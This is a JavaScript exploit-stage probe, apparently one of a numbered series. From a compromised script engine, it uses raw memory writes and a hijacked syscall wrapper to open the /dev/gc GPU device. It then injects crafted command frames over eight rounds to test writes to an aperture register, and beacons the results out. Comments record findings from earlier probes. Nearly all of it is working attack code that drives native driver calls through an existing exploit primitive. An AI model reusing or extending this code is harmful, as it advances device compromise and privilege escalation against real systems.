// probe320 — is 0x2986 (aperture HIGH) writable, and what does writing it do?
// probe319 showed 0x2985 is read-only through SET_CONFIG_REG (wrote 0, still 1)
// and that writing LOW does not stall the frames. probe318 wrote 0x2986=0x70000
// and frames stopped. Test HIGH the same careful way, using the driver's own
// transient value 0x22000:
//   a=b=0, c=0x22000, d=0 and frames alive -> HIGH writable, aperture gated by
//                                              HIGH alone, engine survives
//   a=b=0, c=0x22000, frames dead after R4  -> write commits but stops injection
//   c=b=0                                    -> HIGH also read-only/filtered
globalThis.POC_ROUNDS = 8;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const REG = 0x2986;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let a = 0, b = 0, c = 0, d = 0, r0 = -2, r1 = -2, r2 = -2, r3 = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function setframe(value) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0xc0016800);
  write32(F + 0x08, REG - 0x2000);
  write32(F + 0x0c, value);
  write32(F + 0x10, 0xc0031000);
  write32(F + 0x1c, 0x00000000);
}
function copyframe() {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, REG);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyframe(); return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyA' }, { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readA' }, { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { setframe(0); return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'setZero' }, { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' }, { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }, { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) { copyframe(); return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyB' }, { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readB' }, { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { setframe(0x22000); return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'setHigh' }, { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' }, { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }, { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) { copyframe(); return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyC' }, { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readC' }, { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 6) { setframe(0); return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'setRestore' }, { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' }, { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }, { address: t.errno_fn, args: [], tag: 'errno' }]; }
  copyframe();
  return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyD' }, { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readD' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { r0 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); a = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 2) return false;
  if (R === 3) { r1 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); b = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 4) return false;
  if (R === 5) { r2 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); c = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 6) return false;
  r3 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  d = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P320', `fd=${fd}|a=${h(a)}|b=${h(b)}|c=${h(c)}|d=${h(d)}|fr=${r0},${r1},${r2},${r3}|e${e}`);
}
